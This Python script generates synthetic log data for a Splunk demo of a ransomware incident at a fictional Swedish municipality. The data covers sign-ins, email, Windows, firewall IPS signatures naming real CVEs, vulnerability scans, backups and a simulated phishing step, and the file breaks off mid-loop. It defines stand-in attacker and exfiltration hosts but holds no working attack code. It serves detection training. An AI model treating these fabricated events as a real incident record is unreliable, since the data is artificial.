#!/usr/bin/env python3
"""Generate the synthetic demo data for the nis2_kommun_demo Splunk app.

All event times are stored as offsets in seconds relative to T0, the moment the
ransomware alert fires (02:14 local time "yesterday" when the demo is loaded).
The in-app loader search turns offsets into real timestamps, so the scenario is
always current when it is (re)loaded before a presentation.

Output (written into the app's lookups directory):
  nis2_seed_events.csv.gz  - every event: off, st, src, host, raw (JSON)
  nis2_assets.csv, nis2_identities.csv, nis2_suppliers.csv,
  nis2_art21_controls.csv, nis2_mitre_chain.csv, nis2_services.csv
"""

import csv
import gzip
import io
import json
import os
import random

R = random.Random(20261207)

MIN = 60
H = 3600
DAY = 86400
T0_TOD = 2 * H + 14 * MIN
START = -14 * DAY - T0_TOD
END = 2 * DAY - T0_TOD - 5 * MIN

APP_DIR = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "nis2_kommun_demo")
LOOKUP_DIR = os.path.join(APP_DIR, "lookups")

DOMAIN = "storvik.example"
CASE_ID = "INC-0412"

ATTACKER_IP = "203.0.113.45"
EXFIL_IP = "198.51.100.77"
EXFIL_DOMAIN = "files-transfer.example"
PHISH_DOMAIN = "storvik-lon.example"
PHISH_URL = "https://storvik-login.example/lonespec/verify"
VPN_POOL_IP = "10.250.0.23"
VICTIM = "eva.lindqvist"

events = []


def ev(off, st, _source, _host, **body):
    events.append((int(off), st, _source, _host, body))


def at(day, hh, mm=0, ss=0):
    """Offset for local wall-clock time on a day relative to T0's day (day 0)."""
    return day * DAY + hh * H + mm * MIN + ss - T0_TOD


def tod(off):
    return (off + T0_TOD) % DAY


def is_office(off):
    return 7 * H <= tod(off) <= 17 * H


def office_time(day):
    """Random time on a day following an office-hours curve."""
    hh = R.choices(range(24), weights=[1, 1, 1, 1, 1, 2, 4, 14, 22, 22, 20, 14, 16, 20, 20, 18, 12, 6, 4, 3, 2, 2, 1, 1])[0]
    return at(day, hh, R.randint(0, 59), R.randint(0, 59))


DAYS = range(-14, 2)

# ---------------------------------------------------------------------------
# Organisation: departments, users, assets
# ---------------------------------------------------------------------------

DEPTS = [
    # name, code, users, training completion, mfa enrolment
    ("Kommunledningsförvaltningen", "KLF", 40, 0.88, 0.95),
    ("IT-avdelningen", "ITA", 16, 0.94, 1.00),
    ("Socialförvaltningen", "SOF", 80, 0.54, 0.74),
    ("Barn- och utbildningsförvaltningen", "BUF", 110, 0.71, 0.79),
    ("Vård- och omsorgsförvaltningen", "VOF", 90, 0.63, 0.71),
    ("Samhällsbyggnadsförvaltningen", "SBF", 35, 0.80, 0.90),
    ("Teknik- och VA-förvaltningen", "TVF", 40, 0.82, 0.88),
    ("Kultur- och fritidsförvaltningen", "KFF", 25, 0.76, 0.85),
]
DEPT_BY_CODE = {d[1]: d[0] for d in DEPTS}

TITLES = {
    "KLF": ["Kommunsekreterare", "Ekonom", "HR-specialist", "Kommunikatör", "Utredare", "Registrator"],
    "ITA": ["Systemtekniker", "Nätverkstekniker", "IT-support", "Systemförvaltare"],
    "SOF": ["Socialsekreterare", "Handläggare", "Biståndshandläggare", "Enhetschef", "Familjebehandlare"],
    "BUF": ["Lärare", "Förskollärare", "Rektor", "Skolsköterska", "Fritidspedagog"],
    "VOF": ["Undersköterska", "Sjuksköterska", "Enhetschef", "Arbetsterapeut", "Planerare"],
    "SBF": ["Bygglovshandläggare", "Planarkitekt", "GIS-ingenjör", "Miljöinspektör"],
    "TVF": ["Drifttekniker VA", "Processingenjör", "Fastighetstekniker", "Arbetsledare"],
    "KFF": ["Bibliotekarie", "Fritidsledare", "Kulturutvecklare"],
}

FIRST = ["Anna", "Erik", "Maria", "Lars", "Karin", "Johan", "Sara", "Anders", "Emma", "Per", "Lena", "Mikael",
         "Ida", "Magnus", "Sofia", "Henrik", "Elin", "Jonas", "Malin", "Fredrik", "Linnea", "Daniel", "Hanna",
         "Patrik", "Klara", "Oskar", "Frida", "Niklas", "Ebba", "Mats", "Cecilia", "Jesper", "Amira", "Ali",
         "Fatima", "Mehmet", "Nora", "Viktor", "Helena", "Gustav", "Ingrid", "Tobias", "Josefin", "Ahmed"]
LAST = ["Andersson", "Johansson", "Karlsson", "Nilsson", "Eriksson", "Larsson", "Olsson", "Persson",
        "Svensson", "Gustafsson", "Pettersson", "Jonsson", "Jansson", "Hansson", "Bengtsson", "Lindberg",
        "Lindqvist", "Berg", "Holm", "Sandberg", "Forsberg", "Lundgren", "Engström", "Wikström", "Hosseini",
        "Yilmaz", "Ali", "Sjöberg", "Nyström", "Ekström", "Åberg", "Öberg", "Dahl", "Hedlund", "Strand"]


def ascii_name(s):
    return (s.lower().replace("å", "a").replace("ä", "a").replace("ö", "o").replace("é", "e"))


users = []
seen = set()
for name, code, n, train, mfa in DEPTS:
    for i in range(n):
        while True:
            fn, ln = R.choice(FIRST), R.choice(LAST)
            uid = f"{ascii_name(fn)}.{ascii_name(ln)}"
            if uid not in seen and uid != VICTIM:
                break
        seen.add(uid)
        users.append({
            "user": uid, "full_name": f"{fn} {ln}", "department": name, "dept_code": code,
            "title": R.choice(TITLES[code]),
            "mfa_enrolled": "ja" if R.random() < mfa else "nej",
            "training_completed": "ja" if R.random() < train else "nej",
            "privileged": "ja" if code == "ITA" and R.random() < 0.5 else "nej",
            "account_type": "person",
        })

victim = next(u for u in users if u["dept_code"] == "SOF")
victim.update({"user": VICTIM, "full_name": "Eva Lindqvist", "title": "Handläggare",
               "mfa_enrolled": "ja", "training_completed": "nej"})
for svc, desc in [("svc_backup", "Tjänstekonto backup"), ("svc_sql", "Tjänstekonto SQL"),
                  ("svc_scan", "Tjänstekonto sårbarhetsskanning"), ("svc_print", "Tjänstekonto utskrift")]:
    users.append({"user": svc, "full_name": desc, "department": "IT-avdelningen", "dept_code": "ITA",
                  "title": "Tjänstekonto", "mfa_enrolled": "ej tillämpligt", "training_completed": "ej tillämpligt",
                  "privileged": "ja", "account_type": "tjänstekonto"})
for u in [u for u in users if u["dept_code"] == "ITA" and u["privileged"] == "ja"][:5]:
    users.append({"user": "adm-" + u["user"].split(".")[0], "full_name": u["full_name"] + " (admin)",
                  "department": "IT-avdelningen", "dept_code": "ITA", "title": "Administratörskonto",
                  "mfa_enrolled": "ja", "training_completed": u["training_completed"], "privileged": "ja",
                  "account_type": "admin"})

people = [u for u in users if u["account_type"] == "person"]
admins = [u["user"] for u in users if u["account_type"] == "admin"]

SERVERS = [
    # host, ip, role, dept, criticality, essential, edr, os, backup, supplier
    ("SRV-DC01", "10.10.1.10", "Domänkontrollant", "ITA", "Hög", "ja", "ja", "Windows Server 2022", "Daglig", "Egen drift"),
    ("SRV-DC02", "10.10.1.11", "Domänkontrollant", "ITA", "Hög", "ja", "ja", "Windows Server 2022", "Daglig", "Egen drift"),
    ("SRV-FIL01", "10.10.2.21", "Filserver Socialförvaltningen", "SOF", "Hög", "ja", "ja", "Windows Server 2019", "Daglig", "Egen drift"),
    ("SRV-FIL02", "10.10.2.22", "Filserver gemensam", "KLF", "Hög", "nej", "ja", "Windows Server 2019", "Daglig", "Egen drift"),
    ("SRV-VEEAM01", "10.10.3.30", "Backupserver", "ITA", "Hög", "ja", "nej", "Windows Server 2019", "Ej tillämpligt", "Nordic Backup AB"),
    ("SRV-SOCSYS01", "10.10.4.40", "Verksamhetssystem socialtjänst (app)", "SOF", "Hög", "ja", "ja", "Windows Server 2022", "Daglig", "VerksamhetsData AB"),
    ("SRV-SQL01", "10.10.4.41", "Databasserver", "ITA", "Hög", "ja", "ja", "Windows Server 2022", "Daglig", "Egen drift"),
    ("SRV-WEB01", "10.10.5.50", "E-tjänsteportalen", "KLF", "Hög", "ja", "ja", "Ubuntu 22.04", "Daglig", "Webbpartner Norr AB"),
    ("SRV-EKO01", "10.10.4.42", "Ekonomisystem", "KLF", "Medel", "nej", "ja", "Windows Server 2019", "Daglig", "EkonomiMoln AB"),
    ("SRV-HR01", "10.10.4.43", "Lön och HR", "KLF", "Medel", "nej", "ja", "Windows Server 2019", "Daglig", "LönePartner AB"),
    ("SRV-SKOLA01", "10.10.6.60", "Skolplattform integration", "BUF", "Medel", "nej", "ja", "Windows Server 2022", "Veckovis", "EduSystem AB"),
    ("SRV-VA-SCADA01", "10.20.1.10", "Driftövervakning dricksvatten (SCADA)", "TVF", "Hög", "ja", "nej", "Windows Server 2016", "Veckovis", "VattenAutomation AB"),
    ("SRV-VA-HIST01", "10.20.1.11", "Processhistorik VA", "TVF", "Medel", "ja", "nej", "Windows Server 2016", "Veckovis", "VattenAutomation AB"),
    ("SRV-GIS01", "10.10.7.70", "GIS-server", "SBF", "Låg", "nej", "ja", "Windows Server 2019", "Veckovis", "Egen drift"),
    ("SRV-PRINT01", "10.10.1.20", "Utskriftsserver", "ITA", "Låg", "nej", "ja", "Windows Server 2016", "Ingen", "Egen drift"),
    ("SRV-JUMP01", "10.10.1.30", "Hopp-server administration", "ITA", "Hög", "nej", "ja", "Windows Server 2022", "Daglig", "Egen drift"),
    ("SRV-BACKUP-OFF", "10.30.1.5", "Immutabel backupkopia (extern sajt)", "ITA", "Hög", "ja", "ej tillämpligt", "Hårdnad Linux-appliance", "Ej tillämpligt", "Nordic Backup AB"),
    ("FW-EDGE01", "192.0.2.10", "Brandvägg och SSL-VPN (FortiGate)", "ITA", "Hög", "ja", "ej tillämpligt", "FortiOS 7.2.5", "Konfig daglig", "NätSäkerhet AB"),
    ("SW-CORE01", "10.10.0.1", "Kärnswitch", "ITA", "Hög", "ja", "ej tillämpligt", "Nätverks-OS", "Konfig daglig", "NätSäkerhet AB"),
]

assets = []
for host, ip, role, dept, crit, ess, edr, osn, backup, supplier in SERVERS:
    assets.append({"asset": host, "ip": ip, "category": "OT-system" if "VA-" in host else (
        "Nätverk" if host.startswith(("FW", "SW")) else "Server"), "role": role,
        "department": DEPT_BY_CODE[dept], "criticality": crit, "essential_service": ess,
        "edr_installed": edr, "os": osn, "backup_policy": backup, "supplier": supplier,
        "owner": "IT-chef" if dept == "ITA" else "Förvaltningschef " + dept})

pcs_by_user = {}
pc_list = []
n = 1
for u in people:
    if R.random() < 0.55 or u["user"] == VICTIM:
        host = f"PC-{u['dept_code']}-{n:03d}"
        n += 1
        ip = f"10.{100 + [d[1] for d in DEPTS].index(u['dept_code'])}.{R.randint(1, 30)}.{R.randint(10, 250)}"
        pcs_by_user[u["user"]] = (host, ip)
        pc_list.append(host)
        osn = R.choices(["Windows 11 23H2", "Windows 11 22H2", "Windows 10 22H2"], [6, 3, 1])[0]
        assets.append({"asset": host, "ip": ip, "category": "Klient", "role": "Arbetsstation",
                       "department": u["department"], "criticality": "Låg", "essential_service": "nej",
                       "edr_installed": "ja" if R.random() < 0.95 else "nej", "os": osn,
                       "backup_policy": "Ingen (OneDrive)", "supplier": "Egen drift",
                       "owner": u["user"]})

VICTIM_PC, VICTIM_PC_IP = pcs_by_user[VICTIM]
server_hosts = [s[0] for s in SERVERS if s[0].startswith("SRV") and s[0] != "SRV-BACKUP-OFF"]
server_ip = {s[0]: s[1] for s in SERVERS}
asset_ip = {a["asset"]: a["ip"] for a in assets}

# ---------------------------------------------------------------------------
# Identity provider sign-ins (Microsoft Entra ID style)
# ---------------------------------------------------------------------------

APPS = ["Microsoft 365", "Microsoft Teams", "Verksamhetssystem socialtjänst", "Skolplattformen", "Ekonomisystemet",
        "Lön och HR", "E-tjänsteportalen (handläggare)", "Intranätet"]
DEPT_APPS = {"SOF": ["Verksamhetssystem socialtjänst"], "BUF": ["Skolplattformen"], "KLF": ["Ekonomisystemet", "Lön och HR"],
             "VOF": ["Verksamhetssystem socialtjänst"], "SBF": ["E-tjänsteportalen (handläggare)"]}
SE_CITIES = [("Storvik", "192.0.2."), ("Storvik", "192.0.2."), ("Storvik", "192.0.2."), ("Gävle", "198.18.4."),
             ("Stockholm", "198.18.9."), ("Uppsala", "198.18.12.")]
UAS = ["Mozilla/5.0 (Windows NT 10.0; Win64; x64) Edge/131.0", "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1) Mobile",
       "Microsoft Office/16.0 (Windows NT 10.0)", "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) Safari/605"]


def signin(off, user, app, ip, country="SE", city="Storvik", result="success", mfa="approved", method=None,
           risk="none", ua=None, reason=None):
    body = {"category": "SignInLogs", "user": user, "user_principal_name": f"{user}@{DOMAIN}", "app": app,
            "src_ip": ip, "src_country": country, "src_city": city, "result": result,
            "action": "success" if result == "success" else "failure",
            "mfa_result": mfa, "auth_method": method or ("Microsoft Authenticator push" if mfa != "not_required" else "Lösenord"),
            "risk_level": risk, "user_agent": ua or R.choice(UAS)}
    if reason:
        body["failure_reason"] = reason
    ev(off, "nis2:idp:signin", "EntraID:SignInLogs", "entra-id", **body)


for day in DAYS:
    for u in people:
        if R.random() < 0.18:
            continue
        for _ in range(R.choice([1, 1, 2, 2, 3])):
            off = office_time(day)
            if off > END:
                continue
            city, prefix = R.choice(SE_CITIES)
            apps = APPS[:2] + DEPT_APPS.get(u["dept_code"], [])
            mfa = "approved" if u["mfa_enrolled"] == "ja" else "not_required"
            if R.random() < 0.035:
                signin(off, u["user"], R.choice(apps), prefix + str(R.randint(2, 250)), city=city, result="failure",
                       mfa="not_attempted", reason="Felaktigt lösenord")
                off += R.randint(20, 120)
            signin(off, u["user"], R.choice(apps), prefix + str(R.randint(2, 250)), city=city, mfa=mfa)

# a few benign travel logins and spray noise
for _ in range(25):
    u = R.choice(people)
    signin(office_time(R.choice(list(DAYS)[:-2])), u["user"], "Microsoft 365", f"198.18.{R.randint(20, 60)}.{R.randint(2, 250)}",
           country=R.choice(["NO", "FI", "DK", "ES"]), city="Okänd", mfa="approved", risk="low")
for _ in range(180):
    u = R.choice(people)
    off = R.randint(START, END)
    signin(off, u["user"], "Microsoft 365", f"198.51.100.{R.randint(100, 200)}", country=R.choice(["RU", "CN", "BR", "VN", "US"]),
           city="Okänd", result="failure", mfa="not_attempted", risk="medium", reason="Felaktigt lösenord",
           ua="python-requests/2.31")

# ---------------------------------------------------------------------------
# Email gateway / message trace
# ---------------------------------------------------------------------------

SUBJECTS = ["Kallelse till nämndmöte", "Fakturaunderlag oktober", "Re: Ärende om bistånd", "Schema vecka 49",
            "Protokoll ledningsgrupp", "Inbjudan: utbildning informationssäkerhet", "Re: Bygglovsansökan",
            "Leverans av beställning", "Veckobrev", "Fråga om placering"]
for day in DAYS:
    for _ in range(260):
        off = office_time(day)
        if off > END:
            continue
        rcpt = R.choice(people)["user"]
        verdict = R.choices(["clean", "spam", "phish", "malware"], [86, 11, 2.3, 0.7])[0]
        action = "delivered" if verdict == "clean" else ("quarantined" if verdict in ("spam", "phish") else "blocked")
        sender = R.choice([f"info@leverantor{R.randint(1, 40)}.example", f"noreply@myndighet{R.randint(1, 9)}.example",
                           f"{R.choice(people)['user']}@{DOMAIN}"]) if verdict == "clean" else f"no-reply@{R.choice(['secure-mail', 'docs-share', 'invoice-pay', 'parcel-track'])}.example"
        ev(off, "nis2:email", "email:message_trace", "mail-gateway", event_type="message",
           message_id=f"<{R.getrandbits(48):x}@mail.example>", sender=sender, recipient=f"{rcpt}@{DOMAIN}",
           user=rcpt, subject=R.choice(SUBJECTS) if verdict == "clean" else R.choice(
               ["Ditt paket kunde inte levereras", "Faktura förfallen", "Dela dokument: Q4", "Lösenordet går ut idag"]),
           verdict=verdict, action=action, size_kb=R.randint(8, 900))
    if R.random() < 0.6:
        u = R.choice(people)["user"]
        ev(office_time(day), "nis2:email", "email:user_report", "mail-gateway", event_type="user_report", user=u,
           recipient=f"{u}@{DOMAIN}", subject="Ditt paket kunde inte levereras", verdict="phish", action="reported")

# ---------------------------------------------------------------------------
# Windows Security, Sysmon, FortiGate, O365 background
# ---------------------------------------------------------------------------


def win(off, host, code, sig, **kw):
    body = {"EventCode": code, "signature": sig, "dest": host, "Computer": f"{host.lower()}.{DOMAIN}"}
    body.update(kw)
    ev(off, "nis2:wineventlog", "windows:security", host, **body)


def sysmon(off, host, code, sig, **kw):
    body = {"EventCode": code, "signature": sig, "dest": host}
    body.update(kw)
    ev(off, "nis2:sysmon", "windows:sysmon", host, **body)


for day in DAYS:
    for host in server_hosts:
        for _ in range(R.randint(10, 22)):
            off = office_time(day)
            if off > END:
                continue
            u = R.choice(people)
            src = pcs_by_user.get(u["user"], (None, f"10.10.9.{R.randint(2, 250)}"))[1]
            win(off, host, 4624, "An account was successfully logged on", user=u["user"], src_ip=src,
                LogonType=3, action="success", AuthenticationPackage="Kerberos")
        if R.random() < 0.6:
            u = R.choice(people)
            win(office_time(day), host, 4625, "An account failed to log on", user=u["user"],
                src_ip=pcs_by_user.get(u["user"], ("", "10.10.9.40"))[1], LogonType=3, action="failure",
                Status="0xC000006A")
    for _ in range(70):
        u = R.choice(people)
        off = office_time(day)
        if off > END:
            continue
        win(off, R.choice(["SRV-DC01", "SRV-DC02"]), 4769, "A Kerberos service ticket was requested", user=u["user"],
            src_ip=pcs_by_user.get(u["user"], ("", "10.10.9.41"))[1],
            ServiceName=R.choice(["SRV-FIL01$", "SRV-FIL02$", "SRV-SQL01$", "SRV-SOCSYS01$", "krbtgt"]),
            TicketEncryptionType="0x12", action="success")
    for _ in range(R.randint(0, 3)):
        u = R.choice(people)
        win(office_time(day), "SRV-DC01", 4740, "A user account was locked out", user=u["user"], action="lockout")
    for _ in range(40):
        host = R.choice(pc_list)
        off = office_time(day)
        if off > END:
            continue
        p = R.choice([("C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE", "explorer.exe"),
                      ("C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe", "explorer.exe"),
                      ("C:\\Windows\\System32\\svchost.exe", "services.exe"),
                      ("C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe", "explorer.exe"),
                      ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ccmexec.exe")])
        sysmon(off, host, 1, "Process Create", process=p[0], process_name=p[0].split("\\")[-1],
               parent_process_name=p[1], CommandLine=p[0].split("\\")[-1], user=f"STORVIK\\{R.choice(people)['user']}")

# Firewall: hourly outbound summaries for servers, VPN sessions, IPS drops at the VPN portal
for off in range(START, END, H):
    for host in server_hosts:
        if "VA-" in host:
            continue
        base = 40 if is_office(off) else 8
        mb = max(1, int(R.gauss(base, base * 0.3)))
        if host == "SRV-WEB01":
            mb *= 4
        ev(off + R.randint(0, 3000), "nis2:fortigate", "fortigate:traffic", "FW-EDGE01", type="traffic", subtype="forward",
           action="accept", src=host, src_ip=server_ip[host], dest_ip=f"20.{R.randint(40, 200)}.{R.randint(0, 255)}.{R.randint(1, 254)}",
           dest_port=443, app=R.choice(["Microsoft.Update", "SSL", "Microsoft.Office.365", "HTTPS.BROWSER"]),
           dest_country=R.choice(["Sweden", "Ireland", "Netherlands"]), bytes_out=mb * 1024 * 1024,
           bytes_in=mb * 3 * 1024 * 1024, policy="LAN-to-WAN", duration=R.randint(30, 3500))

vpn_users = R.sample(people, 70)
for day in DAYS:
    for u in R.sample(vpn_users, 25):
        off = office_time(day)
        if off > END:
            continue
        city, prefix = R.choice(SE_CITIES)
        ev(off, "nis2:fortigate", "fortigate:event", "FW-EDGE01", type="event", subtype="vpn", action="tunnel-up",
           user=u["user"], src_ip=prefix + str(R.randint(2, 250)), src_country="Sweden",
           assigned_ip=f"10.250.0.{R.randint(30, 200)}", vpn_type="ssl-web", mfa="none", result="success")

IPS = [("FortiOS.SSL.VPN.Out.Of.Bounds.Write", "CVE-2024-21762", "critical"),
       ("FortiOS.SSL.VPN.Heap.Buffer.Overflow", "CVE-2023-27997", "critical"),
       ("HTTP.URI.SQL.Injection", "", "high"), ("Apache.Log4j.Error.Log.Remote.Code.Execution", "CVE-2021-44228", "critical"),
       ("Nmap.Script.Scanner", "", "low"), ("SSL.Anonymous.Ciphers.Negotiation", "", "medium")]
for _ in range(1900):
    off = R.randint(START, END)
    sig = R.choices(IPS, [10, 5, 6, 3, 14, 4])[0]
    ev(off, "nis2:fortigate", "fortigate:utm", "FW-EDGE01", type="utm", subtype="ips", action="dropped",
       attack=sig[0], cve=sig[1], severity=sig[2], src_ip=f"{R.choice(['45', '91', '185', '193', '103', '5'])}.{R.randint(1, 254)}.{R.randint(0, 255)}.{R.randint(1, 254)}",
       src_country=R.choice(["Russia", "China", "Netherlands", "United States", "Iran", "Brazil", "Vietnam"]),
       dest_ip="192.0.2.10", dest_port=443, dest="FW-EDGE01")

O365_OPS = ["FileAccessed", "FileModified", "MailItemsAccessed", "Send", "FileUploaded", "SharingSet"]
for day in DAYS:
    for _ in range(110):
        u = R.choice(people)
        off = office_time(day)
        if off > END:
            continue
        op = R.choices(O365_OPS, [30, 20, 25, 15, 8, 2])[0]
        ev(off, "nis2:o365", "o365:management:activity", "office365", Operation=op, UserId=f"{u['user']}@{DOMAIN}",
           user=u["user"], ClientIP=R.choice(SE_CITIES)[1] + str(R.randint(2, 250)),
           Workload="SharePoint" if op.startswith("File") or op == "SharingSet" else "Exchange", ResultStatus="Succeeded")

# EDR background alerts
EDR_BG = [("Potentiellt oönskad programvara (PUA)", "low", "T1204"), ("Misstänkt makro i Office-dokument", "medium", "T1204.002"),
          ("Blockerad skadlig fil från webbnedladdning", "medium", "T1105"), ("Avvikande PowerShell-kommando", "medium", "T1059.001"),
          ("Känd skadlig kod borttagen", "high", "T1204")]
for i in range(62):
    off = office_time(R.choice(list(DAYS)))
    if off > END:
        continue
    sig = R.choices(EDR_BG, [30, 10, 12, 6, 4])[0]
    host = R.choice(pc_list)
    ev(off, "nis2:edr", "edr:alerts", "edr-console", alert_id=f"EDR-{10000 + i}", signature=sig[0], severity=sig[1],
       technique_id=sig[2], dest=host, user=R.choice(people)["user"],
       status=R.choice(["Åtgärdad", "Åtgärdad", "Falsklarm", "Åtgärdad automatiskt"]), action="blocked")

# ---------------------------------------------------------------------------
# Vulnerability scans (weekly) and backups (nightly)
# ---------------------------------------------------------------------------

VULNS = [
    ("CVE-2024-21762", "FortiOS SSL-VPN out-of-bounds write (RCE)", 9.8, "critical", ["FW-EDGE01"], 41),
    ("CVE-2024-40711", "Veeam Backup & Replication deserialisering (RCE)", 9.8, "critical", ["SRV-VEEAM01"], 63),
    ("CVE-2024-38063", "Windows TCP/IP IPv6 fjärrkörning av kod", 9.8, "critical", ["SRV-PRINT01", "SRV-VA-SCADA01", "SRV-VA-HIST01"], 35),
    ("CVE-2021-44228", "Apache Log4j fjärrkörning av kod (Log4Shell)", 10.0, "critical", ["SRV-GIS01"], 120),
    ("CVE-2024-6387", "OpenSSH regreSSHion (race condition)", 8.1, "high", ["SRV-WEB01"], 18),
    ("CVE-2024-49138", "Windows CLFS rättighetseskalering", 7.8, "high", ["SRV-FIL01", "SRV-FIL02", "SRV-EKO01", "SRV-HR01"], 22),
    ("CVE-2024-43451", "NTLM-hash exponering via fil", 6.5, "medium", None, 25),
    ("CVE-2024-21412", "Internet Shortcut SmartScreen-förbikoppling", 8.1, "high", None, 30),
    ("CVE-2023-36884", "Office och Windows HTML RCE", 8.8, "high", None, 40),
    ("CVE-2023-44487", "HTTP/2 Rapid Reset (DoS)", 7.5, "high", ["SRV-WEB01"], 50),
    ("SSL-SELF-SIGNED", "Självsignerat certifikat", 4.3, "medium", ["SRV-PRINT01", "SRV-GIS01", "SRV-VA-HIST01"], 200),
    ("SMBV1-ENABLED", "SMBv1 aktiverat", 5.9, "medium", ["SRV-VA-SCADA01", "SRV-VA-HIST01"], 300),
    ("TLS10-ENABLED", "TLS 1.0/1.1 aktiverat", 5.3, "medium", ["SRV-SKOLA01", "SRV-EKO01"], 90),
    ("CVE-2024-30088", "Windows Kernel rättighetseskalering", 7.0, "high", None, 15),
]
SLA = {"critical": 14, "high": 30, "medium": 90, "low": 180}
for scan_no, day in enumerate([-13, -6, -1]):
    scan_off = at(day, 1, 0)
    for cve, sig, cvss, sev, hosts, age in VULNS:
        targets = hosts if hosts else R.sample(pc_list, int(len(pc_list) * R.uniform(0.08, 0.22)))
        for h in targets:
            days_open = age - (-day - 1) if hosts else R.randint(3, age)
            if days_open < 0:
                continue
            fixed = (not hosts) and scan_no == 2 and R.random() < 0.35
            ev(scan_off + R.randint(0, 5400), "nis2:vuln", "vulnscan:findings", "vuln-scanner",
               scan_id=f"SCAN-W{scan_no + 1}", dest=h, dest_ip=asset_ip.get(h, ""), cve=cve, signature=sig, cvss=cvss,
               severity=sev, days_open=days_open, sla_days=SLA[sev], status="fixed" if fixed else "open",
               patch_available="ja" if cve.startswith("CVE") else "konfigurationsändring")

BACKUP_JOBS = [(h, "Daglig") for h in ["SRV-DC01", "SRV-FIL01", "SRV-FIL02", "SRV-SOCSYS01", "SRV-SQL01", "SRV-WEB01",
                                       "SRV-EKO01", "SRV-HR01", "SRV-JUMP01", "SRV-DC02"]]
for day in DAYS:
    for i, (h, _) in enumerate(BACKUP_JOBS):
        off = at(day - 1, 22, 5 + i * 6)
        if off > END:
            continue
        compromised_night = -1 * DAY < off < 0
        if compromised_night:
            status, msg = "Failed", "Backuptjänsten svarar inte (Veeam Backup Service stoppad)"
        elif off > 0:
            status, msg = "Failed", "Ej körd: backupservern isolerad och under återuppbyggnad"
        else:
            status = R.choices(["Success", "Warning", "Failed"], [93, 5, 2])[0]
            msg = {"Success": "Jobbet slutfört", "Warning": "Slutfört med varningar: VSS timeout",
                   "Failed": "Misslyckades: nätverksfel mot målsystem"}[status]
        ev(off, "nis2:backup", "backup:jobs", "SRV-VEEAM01", job_name=f"Daglig - {h}", protected_system=h,
           backup_server="SRV-VEEAM01", status=status, message=msg, size_gb=round(R.uniform(5, 400), 1),
           duration_min=R.randint(8, 95), immutable="nej")
    off = at(day, 4, 30)
    if off <= END:
        ev(off, "nis2:backup", "backup:jobs", "SRV-BACKUP-OFF", job_name="Immutabel kopia (extern sajt)",
           protected_system="Alla kritiska system", backup_server="SRV-BACKUP-OFF",
           status="Success" if off < -1 * H or off > 0 else "Failed", message="Kopia låst (immutable) i 30 dagar",
           size_gb=round(R.uniform(2300, 2600), 1), duration_min=R.randint(120, 180), immutable="ja")

# ---------------------------------------------------------------------------
# Service availability (15 min samples)
# ---------------------------------------------------------------------------

SERVICES = [
    ("E-tjänsteportalen", "ja", "KLF", 4, "SRV-WEB01"),
    ("Verksamhetssystem socialtjänst", "ja", "SOF", 8, "SRV-SOCSYS01"),
    ("Filtjänster", "nej", "ITA", 24, "SRV-FIL01"),
    ("Skolplattformen", "nej", "BUF", 24, "SRV-SKOLA01"),
    ("Ekonomisystemet", "nej", "KLF", 48, "SRV-EKO01"),
    ("Lön och HR", "nej", "KLF", 48, "SRV-HR01"),
    ("Dricksvatten - driftövervakning (SCADA)", "ja", "TVF", 2, "SRV-VA-SCADA01"),
    ("Microsoft 365", "nej", "ITA", 8, "moln"),
    ("Trygghetslarm (vård och omsorg)", "ja", "VOF", 1, "moln"),
]
DDOS_START, DDOS_END = at(-6, 10, 15), at(-6, 11, 40)
SOCSYS_RESTORED = 28 * H + 30 * MIN
FIL_RESTORED = 36 * H
for off in range(START, END, 15 * MIN):
    for name, ess, dept, rto, host in SERVICES:
        status, resp = "up", R.randint(80, 260)
        if name == "E-tjänsteportalen" and DDOS_START <= off <= DDOS_END:
            status, resp = R.choice(["degraded", "down"]), R.randint(4000, 15000)
        if name == "Filtjänster" and -20 * MIN <= off < FIL_RESTORED:
            status, resp = "down", 0
        if name == "Verksamhetssystem socialtjänst" and -15 * MIN <= off < SOCSYS_RESTORED:
            status, resp = "down", 0
        if name == "E-tjänsteportalen" and 0 <= off < 6 * H:
            status, resp = "degraded", R.randint(1500, 4000)
        ev(off, "nis2:service", "monitoring:service", "monitor01", service=name, essential_service=ess,
           department=DEPT_BY_CODE[dept], status=status, response_ms=resp, rto_hours=rto,
           availability=0 if status == "down" else (50 if status == "degraded" else 100))

# ---------------------------------------------------------------------------
# The attack (INC-0412). Offsets relative to T0 (02:14, ransomware alert)
# ---------------------------------------------------------------------------

P0 = -(2 * DAY) + 6 * H  # 08:14 local, two days before T0
chain = []


def step(off, phase, tactic, tid, tname, desc, source_label):
    chain.append({"step": len(chain) + 1, "off": off, "phase": phase, "tactic": tactic, "technique_id": tid,
                  "technique": tname, "description": desc, "data_source": source_label})


# 1. Phishing
recips = R.sample([u for u in people if u["dept_code"] == "SOF" and u["user"] != VICTIM], 36) + [victim]
for i, u in enumerate(recips):
    ev(P0 + i * 7, "nis2:email", "email:message_trace", "mail-gateway", event_type="message",
       message_id=f"<lon-{i:03d}@{PHISH_DOMAIN}>", sender=f"hr-lon@{PHISH_DOMAIN}", recipient=f"{u['user']}@{DOMAIN}",
       user=u["user"], subject="Uppdaterad lönespecifikation – åtgärd krävs", verdict="clean", action="delivered",
       url=PHISH_URL, size_kb=34, campaign="Lönespec-nätfiske")
for i, u in enumerate(R.sample(recips[:-1], 3)):
    ev(P0 + 40 * MIN + i * 23 * MIN, "nis2:email", "email:user_report", "mail-gateway", event_type="user_report",
       user=u["user"], recipient=f"{u['user']}@{DOMAIN}", subject="Uppdaterad lönespecifikation – åtgärd krävs",
       verdict="phish", action="reported", campaign="Lönespec-nätfiske")
ev(P0 + 21 * MIN, "nis2:email", "email:url_click", "mail-gateway", event_type="url_click", user=VICTIM,
   recipient=f"{VICTIM}@{DOMAIN}", url=PHISH_URL, verdict="clean", action="allowed", campaign="Lönespec-nätfiske",
   src_ip=VICTIM_PC_IP)
step(P0, "Initial åtkomst", "Initial Access", "T1566.002", "Phishing: Spearphishing Link",
     "37 medarbetare på Socialförvaltningen får falskt lönebesked. 1 klickar och anger inloggningsuppgifter.", "E-postgateway")

# 2. MFA fatigue from attacker infrastructure
mfa_t = P0 + 25 * MIN
for i in range(14):
